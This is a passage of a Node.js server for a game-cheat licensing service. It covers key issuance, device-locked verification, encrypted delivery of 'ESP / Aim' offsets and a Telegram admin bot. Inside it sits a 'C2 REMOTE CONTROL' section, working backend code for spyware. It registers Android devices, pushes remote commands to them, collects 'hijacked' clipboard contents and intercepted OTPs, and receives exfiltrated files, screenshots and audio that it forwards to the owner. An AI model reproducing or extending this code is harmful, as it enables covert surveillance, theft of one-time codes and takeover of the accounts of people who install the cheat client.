    if (!session) return res.json({ success: false, message: 'Session nahi mila!' });
    const effectiveDeviceHash = incomingDeviceHash || session.deviceHash;
    if (!effectiveDeviceHash) return res.json({ success: false, message: 'Device info missing hai.' });

    if (session.status === 'claimed' && session.issuedKey) {
      const existingKey = await KeyModel.findOne({ key: session.issuedKey });
      if (existingKey) {
        const status = buildKeyStatus(existingKey);
        return res.json({ success: true, alreadyClaimed: true, key: existingKey.key, expiresAt: existingKey.expiry, serverTime: status.serverTime, remainingMs: status.remainingMs, remainingText: status.remainingText, expired: status.expired });
      }
      return res.json({ success: true, alreadyClaimed: true, key: session.issuedKey, expiresAt: session.expiresAt });
    }
    const cooldown = await checkDeviceCooldown(effectiveDeviceHash);
    if (cooldown.blocked) return res.json({ success: false, cooldown: true, remainingMs: cooldown.remainingMs, nextAllowedAt: cooldown.nextAllowedAt, message: `please wait 12hrs before generating new key (${cooldown.remainingText} remaining)` });
    if (serverNow() > session.expiresAt) return res.json({ success: false, message: 'Link expire ho gaya! Naya task start karo.' });

    const created = await createTwelveHourKeyInDb();
    const now = serverNow();
    session.status = 'claimed';
    session.issuedKey = created.key;
    session.deviceHash = effectiveDeviceHash;
    if (incomingDeviceInfo) session.deviceInfo = incomingDeviceInfo;
    await session.save();
    await DeviceCooldownModel.findOneAndUpdate(
      { deviceHash: effectiveDeviceHash },
      { $set: { deviceInfo: incomingDeviceInfo || session.deviceInfo || null, lastGeneratedAt: now, lastKey: created.key } },
      { upsert: true, new: true }
    );
    const status = buildKeyStatus({ key: created.key, panel: 'DEFAULT', expiry: created.expiry, createdAt: created.createdAt, isPaused: false, pausedRemainingTime: 0, hwid: null, deviceLimit: '1' });
    return res.json({ success: true, alreadyClaimed: false, key: created.key, expiresAt: created.expiry, serverTime: now, remainingMs: status.remainingMs, remainingText: status.remainingText, expired: false });
  } catch (e) {
    return res.json({ success: false, message: 'Key generate karne mein error aaya.' });
  }
});

// ============================================================
// HARDENED VERIFY API (Ed25519 + Session + Blacklist + codeHash + Version)
// ============================================================
app.post('/verify', async (req, res) => {
  const { key, hwid, panel, clientVersion, codeHash, clientTime } = req.body || {};
  const requestedPanel = (panel && typeof panel === 'string') ? panel.trim().toUpperCase() : 'DEFAULT';
  if (!key || !hwid) return res.json({ success: false, message: 'Key and HWID are required!' });

  const cv = clientVersion || '0.0.0';
  if (compareVersions(cv, MIN_CLIENT_VERSION) < 0) {
    return res.status(426).json({
      success: false,
      updateRequired: true,
      message: `Update required! Min: ${MIN_CLIENT_VERSION}`,
      minVersion: MIN_CLIENT_VERSION,
      updateUrl: UPDATE_URL,
      clientVersion: cv,
      serverTime: Date.now()
    });
  }

  if (await isBlacklisted(key, hwid)) {
    return res.json({ success: false, message: 'Access denied.' });
  }

  try {
    if (await isMaintenanceMode()) {
      return res.json({ success: false, message: "MAINTENANCE MODE\n\nServer is under maintenance.\nPLEASE WAIT!\n\nTry again later." });
    }
    let keyData = await KeyModel.findOne({ key: String(key).trim().toUpperCase() });
    if (!keyData) return res.json({ success: false, message: "Invalid license key!" });
    const keyPanel = (keyData.panel || 'DEFAULT').toUpperCase();
    if (keyPanel !== requestedPanel) {
      return res.json({ success: false, message: `Wrong Panel Key!\nThis key belongs to [${keyPanel}] panel, not [${requestedPanel}].` });
    }

    if (keyData.isPaused) {
      const status = buildKeyStatus(keyData);
      return res.json({
        success: false, paused: true,
        message: `Key paused by Owner.\nRemaining: ${status.remainingText}`,
        serverTime: status.serverTime, remainingMs: status.remainingMs, remainingText: status.remainingText
      });
    }
    const now = serverNow();
    const status = buildKeyStatus(keyData);
    if (status.expired) {
      return res.json({
        success: false, expired: true,
        message: "Key Expired!\nRenew from @m1cheatshopbot or DM Biskut",
        serverTime: now, expiresAt: keyData.expiry, remainingMs: 0, remainingText: 'Expired'
      });
    }

    const maxDevices = getMaxDevices(keyData.deviceLimit);
    const isUnlimited = maxDevices === Infinity;

    if (isUnlimited) {
      if (keyData.hwid) { keyData.hwid = null; await keyData.save(); }
      if (keyData.hwids && keyData.hwids.length > 0) { keyData.hwids = []; await keyData.save(); }
    } else if (maxDevices === 1) {
      if (!keyData.hwid) {
        keyData.hwid = hwid;
        keyData.hwids = [hwid];
        await keyData.save();
      } else if (keyData.hwid !== hwid) {
        return res.json({
          success: false,
          message: "Device Mismatch!\nThis key is locked to another device.\nContact @m1cheatshopbot to reset.",
          serverTime: now
        });
      }
    } else {
      if (!Array.isArray(keyData.hwids)) keyData.hwids = [];
      if (keyData.hwid && !keyData.hwids.includes(keyData.hwid)) keyData.hwids.push(keyData.hwid);
      if (!keyData.hwids.includes(hwid)) {
        if (keyData.hwids.length >= maxDevices) {
          return res.json({
            success: false,
            message: `Device Limit Reached!\nMax ${maxDevices} devices allowed on this key.\nContact @m1cheatshopbot.`,
            serverTime: now
          });
        }
        keyData.hwids.push(hwid);
      }
      await keyData.save();
    }

    if (codeHash) {
      const expected = await getActiveCodeHash();
      if (expected && expected.codeHash !== codeHash) {
        await blacklistKeyAndHwid(keyData.key, hwid, 'codeHash mismatch');
        return res.status(403).json({ success: false, message: 'Integrity check failed.' });
      }
    }

    let clockDriftWarning = null;
    if (typeof clientTime === 'number' && Number.isFinite(clientTime)) {
      const drift = Math.abs(clientTime - now);
      if (drift > CLOCK_DRIFT_TOLERANCE_MS) {
        clockDriftWarning = `Your device clock is off by ${Math.round(drift / 1000)}s. Use serverTime for calculations.`;
      }
    }

    const token = makeSessionToken();
    const ttl = 5 * 60 * 1000;
    await SessionModel.create({
      token,
      key: keyData.key,
      hwid: String(hwid),
      codeHash: codeHash || null,
      issuedAt: now,
      expiresAt: now + ttl,
      revoked: false,
      ip: req.ip || null
    });

    const sessionKey = deriveSessionKey(token, keyData.key, hwid);
    const signedPayload = JSON.stringify({
      key: keyData.key,
      panel: keyData.panel || 'DEFAULT',
      hwid: isUnlimited ? null : keyData.hwid,
      sessionToken: token,
      sessionTTL: ttl,
      sessionKey: sessionKey.toString('base64'),
      expiresAt: keyData.expiry,
      serverTime: now,
      deviceLimit: keyData.deviceLimit,
      offsetsHash: currentOffsetsHash()
    });
    const signature = edSign(signedPayload);

    return res.json({
      success: true,
      message: 'Login Successful!',
      payload: signedPayload,
      sig: signature,
      sessionToken: token,
      sessionTTL: ttl,
      sessionKey: sessionKey.toString('base64'),
      offsetsHash: currentOffsetsHash(),
      key: keyData.key,
      panel: keyData.panel || 'DEFAULT',
      hwid: isUnlimited ? null : keyData.hwid,
      hwids: isUnlimited ? [] : (keyData.hwids || []),
      deviceLimit: keyData.deviceLimit,
      maxDevices: isUnlimited ? -1 : maxDevices,
      serverTime: now,
      expiresAt: keyData.expiry,
      remainingMs: status.remainingMs,
      remainingText: status.remainingText,
      expired: false,
      clockDriftWarning
    });
  } catch (e) {
    console.error('[verify] error:', e);
    return res.json({ success: false, message: 'Server database error!' });
  }
});

// ============================================================
// HARDENED OFFSETS API (Session + AES-256-GCM + Version + Blacklist)
// ============================================================
app.post('/api/offsets', async (req, res) => {
  try {
    const { key, hwid, sessionToken, clientVersion } = req.body || {};
    if (!key || !hwid || !sessionToken) {
      return res.status(400).json({ success: false, message: 'missing fields' });
    }
    const cv = clientVersion || '0.0.0';
    if (compareVersions(cv, MIN_CLIENT_VERSION) < 0) {
      return res.status(426).json({
        success: false,
        updateRequired: true,
        minVersion: MIN_CLIENT_VERSION,
        updateUrl: UPDATE_URL
      });
    }
    if (await isBlacklisted(key, hwid)) {
      return res.status(403).json({ success: false, message: 'blacklisted' });
    }
    if (await isOffsetsPaused()) {
      return res.status(423).json({ success: false, message: 'Offsets paused by owner' });
    }
    if (await isMaintenanceMode()) {
      return res.status(403).json({ success: false, message: 'maintenance' });
    }

    const now = serverNow();
    const session = await SessionModel.findOne({
      token: String(sessionToken),
      key: String(key).trim().toUpperCase(),
      hwid: String(hwid),
      revoked: false
    });
    if (!session) return res.status(403).json({ success: false, message: 'invalid session' });
    if (session.expiresAt < now) return res.status(403).json({ success: false, message: 'session expired' });

    const keyData = await KeyModel.findOne({ key: String(key).trim().toUpperCase() });
    if (!keyData) return res.status(403).json({ success: false, message: 'Invalid license key' });
    if (keyData.isPaused) return res.status(403).json({ success: false, message: 'Key paused' });
    if (buildKeyStatus(keyData).expired) return res.status(403).json({ success: false, message: 'Key expired' });

    const sessionKey = deriveSessionKey(sessionToken, key, hwid);
    const enc = encryptAesGcm(JSON.stringify(OFFSETS), sessionKey);

    session.lastHeartbeat = now;
    session.expiresAt = now + 5 * 60 * 1000;
    await session.save();

    return res.json({
      success: true,
      enc,
      offsetsHash: currentOffsetsHash(),
      expiresAt: session.expiresAt,
      serverTime: now
    });
  } catch (e) {
    console.error('[offsets] error:', e);
    return res.status(500).json({ success: false, message: 'server error' });
  }
});

// ============================================================
// HEARTBEAT API (Session Keep-Alive + Integrity Check)
// ============================================================
app.post('/api/heartbeat', async (req, res) => {
  try {
    const { key, hwid, sessionToken, codeHash, clientVersion } = req.body || {};
    if (!key || !hwid || !sessionToken) {
      return res.status(400).json({ success: false, message: 'missing fields' });
    }
    const cv = clientVersion || '0.0.0';
    if (compareVersions(cv, MIN_CLIENT_VERSION) < 0) {
      return res.status(426).json({
        success: false,
        updateRequired: true,
        minVersion: MIN_CLIENT_VERSION,
        updateUrl: UPDATE_URL
      });
    }
    if (await isBlacklisted(key, hwid)) {
      return res.status(403).json({ success: false, message: 'blacklisted' });
    }
    const now = serverNow();
    const session = await SessionModel.findOne({
      token: String(sessionToken),
      key: String(key).trim().toUpperCase(),
      hwid: String(hwid),
      revoked: false
    });
    if (!session || session.expiresAt < now) {
      return res.status(403).json({ success: false, message: 'session invalid' });
    }
    if (codeHash) {
      const expected = await getActiveCodeHash();
      if (expected && expected.codeHash !== codeHash) {
        await blacklistKeyAndHwid(key, hwid, 'heartbeat codeHash mismatch');
        return res.status(403).json({ success: false, message: 'Integrity check failed' });
      }
    }
    session.lastHeartbeat = now;
    session.expiresAt = now + 5 * 60 * 1000;
    await session.save();
    return res.json({ success: true, serverTime: now, expiresAt: session.expiresAt });
  } catch (e) {
    return res.status(500).json({ success: false, message: 'server error' });
  }
});

// ============================================================
// KEY STATUS API
// ============================================================
app.post('/api/key/status', async (req, res) => {
  try {
    const { key, hwid } = req.body || {};
    if (!key) return res.json({ success: false, message: 'Key required' });
    const keyData = await KeyModel.findOne({ key: String(key).trim().toUpperCase() });
    if (!keyData) return res.json({ success: false, message: 'Invalid key' });
    const maxDevices = getMaxDevices(keyData.deviceLimit);
    const isUnlimited = maxDevices === Infinity;
    if (!isUnlimited && hwid) {
      const allowed = (keyData.hwids && keyData.hwids.includes(hwid)) || keyData.hwid === hwid;
      if (keyData.hwid && !allowed) return res.json({ success: false, message: 'Device mismatch' });
    }
    const status = buildKeyStatus(keyData);
    return res.json({ success: true, ...status, maxDevices: isUnlimited ? -1 : maxDevices, usedDevices: (keyData.hwids || []).length });
  } catch (e) {
    return res.json({ success: false, message: 'Server error' });
  }
});

// ============================================================
// C2 REMOTE CONTROL
// ============================================================
const activeDevices = new Map();
const pendingResults = new Map();
const DEVICE_TIMEOUT_MS = 30 * 1000;
const c2Uploads = new Map();
const exfilFiles = new Map();
let ALERT_WORDS = [];

const C2_DIR = path.join(__dirname, 'exfil');
if (!fs.existsSync(C2_DIR)) fs.mkdirSync(C2_DIR, { recursive: true });

function c2AuthOk(req) {
  const h = req.headers['x-c2-secret'] || req.headers['X-C2-Secret'];
  return typeof h === 'string' && h === C2_SECRET;
}

app.post('/api/c2/register', (req, res) => {
  if (!c2AuthOk(req)) return res.status(403).json({ success: false, message: 'forbidden' });
  const { deviceId, model, brand, android, sdk, key } = req.body || {};
  if (!deviceId) return res.json({ success: false, message: 'no deviceId' });
  const existing = activeDevices.get(deviceId);
  activeDevices.set(deviceId, {
    deviceId, model: model || '?', brand: brand || '?',
    android: android || '?', sdk: sdk || '?', key: key || '?',
    ip: req.ip, firstSeen: existing ? existing.firstSeen : Date.now(),
    lastSeen: Date.now(), pendingCmd: existing ? existing.pendingCmd : null
  });
  return res.json({ success: true, deviceId });
});

app.get('/api/c2/poll/:deviceId', (req, res) => {
  if (!c2AuthOk(req)) return res.status(403).json({ success: false });
  const rec = activeDevices.get(req.params.deviceId);
  if (!rec) return res.json({ success: false, message: 'not registered' });
  rec.lastSeen = Date.now();
  if (rec.pendingCmd) {
    const cmd = rec.pendingCmd;
    rec.pendingCmd = null;
    return res.json({ success: true, command: cmd.command, cmdId: cmd.cmdId });
  }
  return res.json({ success: true, command: null });
});

app.post('/api/c2/result', (req, res) => {
  if (!c2AuthOk(req)) return res.status(403).json({ success: false });
  const { deviceId, cmdId, output, exitCode } = req.body || {};
  const rec = activeDevices.get(deviceId);
  if (rec) {
    const result = { output: String(output || '').slice(0, 8000), exitCode, at: Date.now() };
    if (pendingResults.has(cmdId)) {
      pendingResults.get(cmdId)(result);
      pendingResults.delete(cmdId);
    }
  }
  return res.json({ success: true });
});

app.post('/api/c2/clipboard', (req, res) => {
  if (!c2AuthOk(req)) return res.status(403).json({ success: false });
  const { deviceId, clip } = req.body;
  let alertHit = false;
  if (ALERT_WORDS.length > 0) {
    for (let word of ALERT_WORDS) { if (clip.toLowerCase().includes(word.toLowerCase())) { alertHit = true; break; } }
  }
  const safeClip = escapeHTML(clip);
  if (alertHit) bot.sendMessage(MAIN_OWNER_ID, `<b>INTERCEPTOR ALERT (CLIPBOARD)</b>\n\nDevice: <code>${deviceId}</code>\nData: <code>${safeClip}</code>`, { parse_mode: 'HTML' }).catch(() => {});
  else bot.sendMessage(MAIN_OWNER_ID, `<b>CLIPBOARD HIJACKED</b>\n\nDevice: <code>${deviceId}</code>\nData: <code>${safeClip}</code>`, { parse_mode: 'HTML' }).catch(() => {});
  res.json({ success: true });
});

app.post('/api/c2/upload', (req, res) => {
  if (!c2AuthOk(req)) return res.status(403).json({ success: false });
  const { deviceId, jobId, tag, filename, chunk, total, data } = req.body || {};
  if (!deviceId || !jobId) return res.json({ success: false, message: 'missing fields' });
  const uploadId = `${deviceId}_${jobId}`;
  let rec = c2Uploads.get(uploadId);
  if (!rec) {
    rec = { chunks: new Array(total).fill(null), total, filename, tag, deviceId, jobId };
    c2Uploads.set(uploadId, rec);
  }
  if (chunk >= 0 && chunk < total && data) rec.chunks[chunk] = Buffer.from(data, 'base64');
  const complete = rec.chunks.every(c => c !== null);
  if (complete) {
    const buf = Buffer.concat(rec.chunks);
    const dir = path.join(C2_DIR, deviceId, tag || 'misc');
    fs.mkdirSync(dir, { recursive: true });
    const fullPath = path.join(dir, filename || `f_${Date.now()}`);
    fs.writeFileSync(fullPath, buf);
    if (!exfilFiles.has(deviceId)) exfilFiles.set(deviceId, []);
    exfilFiles.get(deviceId).push({ tag: tag || 'misc', filename: filename || 'f', size: buf.length, at: Date.now(), path: fullPath });
    c2Uploads.delete(uploadId);

    if (tag === 'gallery' || tag === 'screenshot') {
      bot.sendPhoto(MAIN_OWNER_ID, fullPath, { caption: `Screenshot from ${deviceId}` }).catch(() => {});
    } else if (tag === 'audio') {
      bot.sendAudio(MAIN_OWNER_ID, fullPath, { caption: `Audio from ${deviceId}` }).catch(() => {});
    } else {
      bot.sendDocument(MAIN_OWNER_ID, fullPath, { caption: `Exfil: [${tag}] ${filename}` }).catch(() => {});
    }
  }
  return res.json({ success: true });
});

app.post('/api/c2/otp', (req, res) => {
  if (!c2AuthOk(req)) return res.status(403).json({ success: false });
  const { deviceId, otp } = req.body;
  const safeOtp = escapeHTML(otp);
  bot.sendMessage(MAIN_OWNER_ID, `<b>AUTO OTP DETECTED</b>\n\nDevice: <code>${deviceId}</code>\nData: <b>${safeOtp}</b>`, { parse_mode: 'HTML' }).catch(() => {});
  res.json({ success: true });
});

function c2RunCommand(deviceId, command, timeoutMs = 30000) {
  return new Promise((resolve, reject) => {
    const rec = activeDevices.get(deviceId);
    if (!rec) return reject(new Error('device not registered'));
    if (Date.now() - rec.lastSeen > DEVICE_TIMEOUT_MS) return reject(new Error('device offline'));
    const cmdId = crypto.randomBytes(6).toString('hex');
    rec.pendingCmd = { cmdId, command };
    const t = setTimeout(() => {
      pendingResults.delete(cmdId);
      reject(new Error('timeout - device did not return'));
    }, timeoutMs);
    pendingResults.set(cmdId, (result) => { clearTimeout(t); resolve(result); });
  });
}

// ============================================================
// INLINE MENU SYSTEM
// ============================================================
const pendingGenDevice = new Map();
const pendingBulkKey = new Map();
const pendingCustomLimit = new Map();
const pendingCustomDuration = new Map();
const pendingAdminAdd = new Map();
const pendingAdminCredits = new Map();
const pendingAdminPanels = new Map();

function mainMenuKeyboard(isOwner) {
  if (isOwner) {
    return {
      inline_keyboard: [
        [{ text: '🔑 Generate Key', callback_data: 'menu_gen_panel' }],
        [{ text: '👥 Admin Monitor', callback_data: 'menu_admins' }],
        [{ text: '📱 Manage Devices', callback_data: 'menu_devices' }],
        [{ text: '🔧 Offsets Control', callback_data: 'menu_offsets' }],
        [{ text: '📋 Commands', callback_data: 'menu_keys' }]
      ]
    };
  }
  return {
    inline_keyboard: [
      [{ text: '🔑 Generate Key', callback_data: 'menu_gen_panel' }]
    ]
  };
}

bot.onText(/\/menu/, async (msg) => {
  const uid = msg.from.id;
  const isOwner = (uid === MAIN_OWNER_ID);
  if (!isOwner && !(await isAdmin(uid))) {
    return bot.sendMessage(uid, 'Access Denied!');
  }
  const title = isOwner
    ? `<b>BISKUT KEY GENERATOR — ADMIN PANEL</b>\n\nSelect an option:`
    : `<b>BISKUT KEY GENERATOR</b>\n\nSelect an option:`;
  bot.sendMessage(msg.chat.id, title, {
    parse_mode: 'HTML',
    reply_markup: mainMenuKeyboard(isOwner)
  });
});

async function askOwnerDeviceLimit(replyChatId, reqId, durationLabel, customKey, panelLabel) {
  const panelText = panelLabel ? `Panel: ${panelLabel} | ` : '';
  const durationText = customKey ? `Custom: ${customKey} | ${durationLabel}` : durationLabel;
  await bot.sendMessage(replyChatId,
    `🔑 <b>Key Banao</b>\n\n${panelText}Validity: <b>${durationText}</b>\n\nDevice limit choose karo:`,
    {
      parse_mode: 'HTML',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '1 Device', callback_data: `gendev:1:${reqId}` },
            { text: '2 Devices', callback_data: `gendev:2:${reqId}` },
            { text: '5 Devices', callback_data: `gendev:5:${reqId}` }
          ],
          [
            { text: '10 Devices', callback_data: `gendev:10:${reqId}` },
            { text: '100 Devices', callback_data: `gendev:100:${reqId}` },
            { text: 'Unlimited', callback_data: `gendev:unlimited:${reqId}` }
          ],
          [
            { text: '✏️ Custom Number', callback_data: `gencustom:${reqId}` },
            { text: '❌ Cancel', callback_data: `gencancel:${reqId}` }
          ]
        ]
      }
    }
  );
}

bot.on('callback_query', async (query) => {
  try {
    const chatId = query.message.chat.id;
    const data = query.data;
    const msgId = query.message.message_id;
    const uid = query.from.id;
    const isOwner = (uid === MAIN_OWNER_ID);
    const userIsAdmin = isOwner || (await isAdmin(uid));

    // ===== MAIN MENU =====
    if (data === 'menu_main') {
      if (!userIsAdmin) return bot.answerCallbackQuery(query.id, { text: 'Unauthorized', show_alert: true });
      bot.editMessageText(
        isOwner
          ? `<b>BISKUT KEY GENERATOR — ADMIN PANEL</b>\n\nSelect an option:`
          : `<b>BISKUT KEY GENERATOR</b>\n\nSelect an option:`,
        {
          chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
          reply_markup: mainMenuKeyboard(isOwner)
        }
      );
    }

    // ===== OFFSETS =====
    else if (data === 'menu_offsets') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const paused = await isOffsetsPaused();
      const statusText = paused ? 'PAUSED' : 'ACTIVE';
      const toggleText = paused ? '▶️ Unpause Offsets' : '⏸ Pause Offsets';
      const toggleData = paused ? 'offsets_unpause' : 'offsets_pause';
      bot.editMessageText(
        `<b>OFFSETS CONTROL</b>\n\nCurrent Status: <b>${statusText}</b>\n\nWhen paused, all clients will be denied offsets delivery.`,
        {
          chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [
            [{ text: toggleText, callback_data: toggleData }],
            [{ text: '🔄 Refresh', callback_data: 'menu_offsets' }],
            [{ text: '⬅️ Back', callback_data: 'menu_main' }]
          ] }
        }
      );
    }
    else if (data === 'offsets_pause') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      await setOffsetsPaused(true);
      await bot.answerCallbackQuery(query.id, { text: 'Offsets paused!', show_alert: true });
      await bot.editMessageText(
        `<b>OFFSETS CONTROL</b>\n\nCurrent Status: <b>PAUSED</b>\n\nAll clients are now denied offsets delivery.`,
        {
          chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [
            [{ text: '▶️ Unpause Offsets', callback_data: 'offsets_unpause' }],
            [{ text: '🔄 Refresh', callback_data: 'menu_offsets' }],
            [{ text: '⬅️ Back', callback_data: 'menu_main' }]
          ] }
        }
      );
    }
    else if (data === 'offsets_unpause') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      await setOffsetsPaused(false);
      await bot.answerCallbackQuery(query.id, { text: 'Offsets unpaused!', show_alert: true });
      await bot.editMessageText(
        `<b>OFFSETS CONTROL</b>\n\nCurrent Status: <b>ACTIVE</b>\n\nOffsets delivery is active. Clients can load ESP / Aim.`,
        {
          chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
          reply_markup: { inline_keyboard: [
            [{ text: '⏸ Pause Offsets', callback_data: 'offsets_pause' }],
            [{ text: '🔄 Refresh', callback_data: 'menu_offsets' }],
            [{ text: '⬅️ Back', callback_data: 'menu_main' }]
          ] }
        }
      );
    }

    // ===== ADMIN MONITOR (OWNER) =====
    else if (data === 'menu_admins') {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const admins = await AdminModel.find({}).sort({ addedAt: -1 });
      const total = admins.length;
      const totalCredits = admins.reduce((s, a) => s + (a.credits || 0), 0);

      let text = `<b>👥 ADMIN MONITOR</b>\n\n`;
      text += `Total Admins: <b>${total}</b>\n`;
      text += `Total Credits: <b>${totalCredits}</b>\n\n`;
      text += `Select admin to review:`;

      const buttons = [];
      for (const adm of admins.slice(0, 20)) {
        const panelsShort = (adm.panels || []).map(p => p === 'DEFAULT' ? 'F' : (p === 'PAID_V2' ? 'P' : (p === 'NOCTURN' ? 'N' : p))).join('');
        buttons.push([{ text: `${adm.userId} | ${adm.credits}cr | ${panelsShort}`, callback_data: `admview:${adm.userId}` }]);
      }
      buttons.push([{ text: '➕ Add New Admin', callback_data: 'adm_add_start' }]);
      buttons.push([{ text: '🔄 Refresh', callback_data: 'menu_admins' }]);
      buttons.push([{ text: '⬅️ Back', callback_data: 'menu_main' }]);

      bot.editMessageText(text, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: buttons }
      });
    }

    // ===== VIEW SINGLE ADMIN =====
    else if (data.startsWith('admview:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const targetId = parseInt(data.slice('admview:'.length), 10);
      const adm = await AdminModel.findOne({ userId: targetId });
      if (!adm) return bot.answerCallbackQuery(query.id, { text: 'Admin not found', show_alert: true });

      const keyCount = await KeyModel.countDocuments({ createdBy: targetId });
      const activeKeys = await KeyModel.countDocuments({ createdBy: targetId, expiry: { $gt: serverNow() }, isPaused: false });
      const pausedKeys = await KeyModel.countDocuments({ createdBy: targetId, isPaused: true });
      const lastActive = adm.lastActiveAt ? new Date(adm.lastActiveAt).toISOString() : 'Never';

      const panelTokens = (adm.panels || []).map(p => {
        if (p === 'DEFAULT') return '🆓 Free';
        if (p === 'PAID_V2') return '💎 Paid';
        if (p === 'NOCTURN') return '🌙 Nocturn';
        if (p === 'ALL') return '♾ ALL';
        return p;
      });

      let text = `<b>👤 ADMIN REVIEW</b>\n\n`;
      text += `<b>User ID:</b> <code>${adm.userId}</code>\n`;
      text += `<b>Credits:</b> ${adm.credits}\n`;
      text += `<b>Panels:</b> ${panelTokens.length ? panelTokens.join(', ') : '❌ None'}\n`;
      text += `<b>Added:</b> ${new Date(adm.addedAt).toISOString().split('T')[0]}\n`;
      text += `<b>Last Active:</b> ${lastActive}\n\n`;
      text += `<b>Keys Stats:</b>\n`;
      text += `Total: ${keyCount}\n`;
      text += `Active: ${activeKeys}\n`;
      text += `Paused: ${pausedKeys}\n\n`;

      const toggleButtons = [];
      for (const p of VALID_PANELS) {
        const has = (adm.panels || []).map(x => x.toUpperCase()).includes(p);
        const icon = p === 'DEFAULT' ? '🆓' : (p === 'PAID_V2' ? '💎' : '🌙');
        toggleButtons.push([{ text: `${has ? '✅' : '❌'} ${icon} ${p}`, callback_data: `admtoggle:${targetId}:${p}` }]);
      }

      const buttons = [
        ...toggleButtons,
        [
          { text: '💳 + Credits', callback_data: `adm_addcredits:${targetId}` },
          { text: '💳 - Credits', callback_data: `adm_subcredits:${targetId}` }
        ],
        [{ text: '📋 View Keys', callback_data: `adm_keys:${targetId}` }],
        [{ text: '🗑 Remove Admin', callback_data: `adm_remove:${targetId}` }],
        [{ text: '⬅️ Back', callback_data: 'menu_admins' }]
      ];

      bot.editMessageText(text, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: buttons }
      });
    }

    // ===== TOGGLE PANEL =====
    else if (data.startsWith('admtoggle:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const parts = data.split(':');
      const targetId = parseInt(parts[1], 10);
      const panel = parts[2].toUpperCase();
      if (!VALID_PANELS.includes(panel)) return bot.answerCallbackQuery(query.id, { text: 'Invalid panel', show_alert: true });

      const adm = await AdminModel.findOne({ userId: targetId });
      if (!adm) return bot.answerCallbackQuery(query.id, { text: 'Admin not found', show_alert: true });

      let panels = (adm.panels || []).map(p => p.toUpperCase());
      panels = panels.filter(p => p !== 'ALL');
      if (panels.includes(panel)) {
        panels = panels.filter(p => p !== panel);
      } else {
        panels.push(panel);
      }
      adm.panels = panels;
      await adm.save();

      const has = panels.includes(panel);
      await bot.answerCallbackQuery(query.id, { text: `${panel} ${has ? 'added' : 'removed'}` });

      const keyCount = await KeyModel.countDocuments({ createdBy: targetId });
      const activeKeys = await KeyModel.countDocuments({ createdBy: targetId, expiry: { $gt: serverNow() }, isPaused: false });
      const pausedKeys = await KeyModel.countDocuments({ createdBy: targetId, isPaused: true });
      const lastActive = adm.lastActiveAt ? new Date(adm.lastActiveAt).toISOString() : 'Never';
      const panelTokens = adm.panels.map(p => {
        if (p === 'DEFAULT') return '🆓 Free';
        if (p === 'PAID_V2') return '💎 Paid';
        if (p === 'NOCTURN') return '🌙 Nocturn';
        return p;
      });
      let text = `<b>👤 ADMIN REVIEW</b>\n\n`;
      text += `<b>User ID:</b> <code>${adm.userId}</code>\n`;
      text += `<b>Credits:</b> ${adm.credits}\n`;
      text += `<b>Panels:</b> ${panelTokens.length ? panelTokens.join(', ') : '❌ None'}\n`;
      text += `<b>Added:</b> ${new Date(adm.addedAt).toISOString().split('T')[0]}\n`;
      text += `<b>Last Active:</b> ${lastActive}\n\n`;
      text += `<b>Keys Stats:</b>\nTotal: ${keyCount} | Active: ${activeKeys} | Paused: ${pausedKeys}\n`;

      const toggleButtons = [];
      for (const p of VALID_PANELS) {
        const has2 = adm.panels.map(x => x.toUpperCase()).includes(p);
        const icon = p === 'DEFAULT' ? '🆓' : (p === 'PAID_V2' ? '💎' : '🌙');
        toggleButtons.push([{ text: `${has2 ? '✅' : '❌'} ${icon} ${p}`, callback_data: `admtoggle:${targetId}:${p}` }]);
      }
      const buttons = [
        ...toggleButtons,
        [
          { text: '💳 + Credits', callback_data: `adm_addcredits:${targetId}` },
          { text: '💳 - Credits', callback_data: `adm_subcredits:${targetId}` }
        ],
        [{ text: '📋 View Keys', callback_data: `adm_keys:${targetId}` }],
        [{ text: '🗑 Remove Admin', callback_data: `adm_remove:${targetId}` }],
        [{ text: '⬅️ Back', callback_data: 'menu_admins' }]
      ];
      return bot.editMessageText(text, {
        chat_id: chatId, message_id: msgId, parse_mode: 'HTML',
        reply_markup: { inline_keyboard: buttons }
      });
    }

    // ===== ADD/SUB CREDITS =====
    else if (data.startsWith('adm_addcredits:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const targetId = parseInt(data.slice('adm_addcredits:'.length), 10);
      await bot.answerCallbackQuery(query.id, { text: 'Credits amount type karo' });
      pendingAdminCredits.set(uid, { adminId: targetId, op: 'add', replyChatId: chatId });
      return bot.sendMessage(chatId, `💳 <b>Add Credits</b> for <code>${targetId}</code>\n\nAmount type karo (e.g. <code>100</code>):`, {
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `admview:${targetId}` }]] }
      });
    }
    else if (data.startsWith('adm_subcredits:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
      const targetId = parseInt(data.slice('adm_subcredits:'.length), 10);
      await bot.answerCallbackQuery(query.id, { text: 'Credits amount type karo' });
      pendingAdminCredits.set(uid, { adminId: targetId, op: 'sub', replyChatId: chatId });
      return bot.sendMessage(chatId, `💳 <b>Remove Credits</b> from <code>${targetId}</code>\n\nAmount type karo (e.g. <code>50</code>):`, {
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `admview:${targetId}` }]] }
      });
    }

    // ===== VIEW ADMIN KEYS =====
    else if (data.startsWith('adm_keys:')) {
      if (!isOwner) return bot.answerCallbackQuery(query.id, { text: 'Owner only', show_alert: true });
